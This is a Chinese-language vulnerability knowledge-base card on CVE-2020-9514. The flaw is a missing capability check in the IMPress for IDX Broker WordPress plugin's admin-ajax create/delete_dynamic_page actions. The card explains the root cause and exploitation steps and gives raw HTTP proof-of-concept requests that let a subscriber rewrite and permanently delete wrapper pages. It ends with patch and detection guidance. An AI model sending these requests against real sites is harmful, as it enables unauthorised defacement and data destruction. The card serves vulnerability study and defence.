---
id: web-generic-auth-wordpress-idx-broker-wrapper-page-missing-capability
title: WordPress IMPress for IDX Broker 的 wp_ajax create/delete_dynamic_page 缺能力校验：订阅者可修改并永久删除任意 wrapper 页面（CVE-2020-9514）
type: scenario
domain: web
path: web/generic/auth
technique: wordpress-ajax-missing-capability-check
tags:
- web
- wordpress
- plugin
- authorization
- missing-capability-check
- ajax
- subscriber
- idor
- php
- cve-2020-9514
cve:
- CVE-2020-9514
severity: medium
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: <= 2.6.1（原文标记）
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T23:02:50+08:00'
  notes: 已对照原文全文与图10/11/16/18/20核对：idx_ajax_create_dynamic_page 读取 post_title/wrapper_page_id、设置 ID 后 wp_insert_post（post_type=idx-wrapper、status=publish）并 update_option/update_post_meta（图10）；idx_ajax_delete_dynamic_page 调 wp_delete_post(id, force_delete:true) 再 wp_trash_post（图11）；订阅者 user1 请求 action=create_dynamic_page&wrapper_page_id=6 返回 {"wrapper_page_id":6,"wrapper_page_name":"Properties"}（图16）、delete 请求 200（图18）；2.6.2 补丁为 current_user_can(publish_posts/edit_others_posts)+idx-settings-wrapper-create-nonce 校验（图20）均一致。affected_versions <=2.6.1 与 CVE-2020-9514 为原文明确，保留。未验证点：未搭建 WordPress 复现；“任意 post 类型也可被改写”卡内已标注为未验证扩展面。与 REST 权限回调卡入口/sink 不同，独立保留。
url: /docs/web/generic/auth/web-generic-auth-wordpress-idx-broker-wrapper-page-missing-capability/
draft: false
kb_aliases:
- CVE-2020-9514
- IMPress for IDX Broker 越权
- create_dynamic_page
- delete_dynamic_page
- wrapper 页面越权修改删除
---

## 一句话结论

IMPress for IDX Broker 插件把 `create_dynamic_page`/`delete_dynamic_page` 两个 AJAX 动作注册在 `wp_ajax_` 上，回调里既没有 `current_user_can()` 也没有 nonce，就直接用攻击者提交的 `wrapper_page_id` 调 `wp_insert_post()`/`wp_delete_post(..., true)`；订阅者账号可以改写任意 wrapper 页面的标题与内容（作者被改成自己）并永久删除页面（CVE-2020-9514）。

## 原理

- WordPress 的 `admin-ajax.php` 只做 `is_user_logged_in()` 判断（“是否登录”），然后执行 `do_action("wp_ajax_{action}")`；`wp_ajax_` 钩子对任意角色开放，真正的权限判断必须由插件回调实现。
- `Wrappers` 类构造函数（wrappers.php 第 17–18 行）注册了 `wp_ajax_create_dynamic_page` 与 `wp_ajax_delete_dynamic_page`，对应的 `idx_ajax_create_dynamic_page()`/`idx_ajax_delete_dynamic_page()` 内没有任何 `current_user_can('edit_others_posts')`、`current_user_can('delete_others_posts')` 或 `check_ajax_referer()`。
- 创建/更新分支：`idx_ajax_create_dynamic_page()` 读取 `$_POST['post_title']`（缺省 `'Properties'`）与 `$_POST['wrapper_page_id']`；只要 `wrapper_page_id` 非空就设置 `$new_post['ID']`，随后 `wp_insert_post()` 按该 ID 更新既有文章，把 `post_type` 设为 `idx-wrapper`、`post_status` 设为 `publish`，并更新插件 option 与 `idx-wrapper-page` 元字段。WordPress 的能力检查位于 REST/后台 UI 等调用方，`wp_insert_post()` 本身不检查当前用户能否编辑该文章，所以“传别人的 ID”在这里没有任何阻碍。
- 删除分支：`idx_ajax_delete_dynamic_page()` 读取 `$_POST['wrapper_page_id']` 后执行 `wp_delete_post($id, true)`（force delete，绕过回收站）再 `wp_trash_post($id)`，同样不做归属与能力判断。
- 影响成立的原因：`wrapper_page_id` 完全来自请求体，回调把它当成“当前用户自己的页面”使用；插件自己的后台页面（Wrappers → Edit Wrapper）本应只有管理员可用，AJAX 端却对订阅者敞开，形成“UI 有权限、接口无权限”的典型缺口。
- 原文补丁（2.6.2）在回调开头加 `if (!current_user_can('publish_posts') && !current_user_can('edit_others_posts')) wp_die();`，并校验 `idx-settings-wrapper-create-nonce`，证明修复点正是缺失的能力校验与 nonce。

## 触发条件

- 目标安装并启用 IMPress for IDX Broker <= 2.6.1（原文标记）；
- 攻击者持有任意已登录账号，订阅者即可；
- 站点存在 `idx-wrapper` 类型的包装页（管理员创建过 Global/自定义 Wrapper 页面）；
- 攻击者能获知目标页面 ID：公开 wrapper 页面 URL（`/?idx-wrapper=<slug>`）与页面 body class（如 `postid-6`）均可暴露。

## 利用步骤

1. 管理员在 IMPress → Wrappers 中创建包装页（原文创建了标题 `demo`、内容 `demo123` 的页面）。
2. 以未登录/低权限身份访问该 wrapper 页面，从 body class（`postid-6`）或链接中取得页面 ID。
3. 以订阅者 `user1` 登录，向 `admin-ajax.php` 发送 `action=create_dynamic_page&wrapper_page_id=6`；响应返回 `{"wrapper_page_id":6,"wrapper_page_name":"Properties"}`，页面标题/内容被改写，作者变为 user1。
4. 再发送 `action=delete_dynamic_page&wrapper_page_id=6`；页面被 force delete，前台访问返回 404/“页面未找到”。

## PoC

```http
POST /wordpress/wp-admin/admin-ajax.php HTTP/1.1
Host: target
Cookie: wordpress_logged_in_<hash>=user1%7C...（订阅者会话）
Content-Type: application/x-www-form-urlencoded

action=create_dynamic_page&wrapper_page_id=6
```

```text
HTTP/1.1 200 OK

{"wrapper_page_id":6,"wrapper_page_name":"Properties"}
```

```http
POST /wordpress/wp-admin/admin-ajax.php HTTP/1.1
Host: target
Cookie: wordpress_logged_in_<hash>=user1%7C...（订阅者会话）
Content-Type: application/x-www-form-urlencoded

action=delete_dynamic_page&wrapper_page_id=6
```

```text
HTTP/1.1 200 OK
```

删除后前台 `/?idx-wrapper=properties` 显示“页面未找到”。

## 变体与关联

- 变体：`post_title` 参数可控，订阅者还可把页面标题改成任意文本做内容篡改/钓鱼；创建分支返回 JSON 中带页面 ID 与名称，可批量枚举。
- 未验证的扩展面：代码未校验 `wrapper_page_id` 的目标类型与归属，任何存在的 post ID 都会进入 `wp_insert_post()` 更新路径（并被改写为 `idx-wrapper`）；原文只演示了 wrapper 页面，其他 post 类型上的效果需实测，不能直接当作已证结论。
- 关联：[[web-generic-auth-wordpress-rest-route-missing-permission-callback]]（同一 CMS 的“接口忘记权限校验”，入口是 REST 路由；本卡入口是 admin-ajax 的 `wp_ajax_` 钩子）。
- 关联：[[web-generic-xss-wordpress-idx-broker-recaptcha-update-option-stored-xss]]（同插件同版本的另一 CVE，形成“低权限账号 → 后台 XSS/页面篡改”的组合面）。
- 同类根因：WordPress 插件把后台功能挂到 `wp_ajax_` 而非 `wp_ajax_nopriv_` 即认为安全，忽略“登录 ≠ 有权限”。

## 检测与防御

- 防御：每个 `wp_ajax_` 回调开头执行 `current_user_can('manage_options')`（或更细粒度能力）并 `check_ajax_referer()`/`wp_verify_nonce()`；升级到 2.6.2+（补丁即加能力校验与 nonce）。
- 防御：对 `wrapper_page_id` 做 `absint()` 并比对 `get_post_type()`/`post_author`，拒绝非本人或非 `idx-wrapper` 的 ID。
- 检测：审计插件源码中 `wp_ajax_` 注册点与回调内是否出现 `wp_insert_post`/`wp_delete_post`/`wp_update_post` 且无 `current_user_can`；监控订阅者账号请求 `action=create_dynamic_page|delete_dynamic_page`。
- 检测：包装页内容/作者异常变更或突然 404；WordPress 审计日志中低权限用户的 admin-ajax POST 高峰。
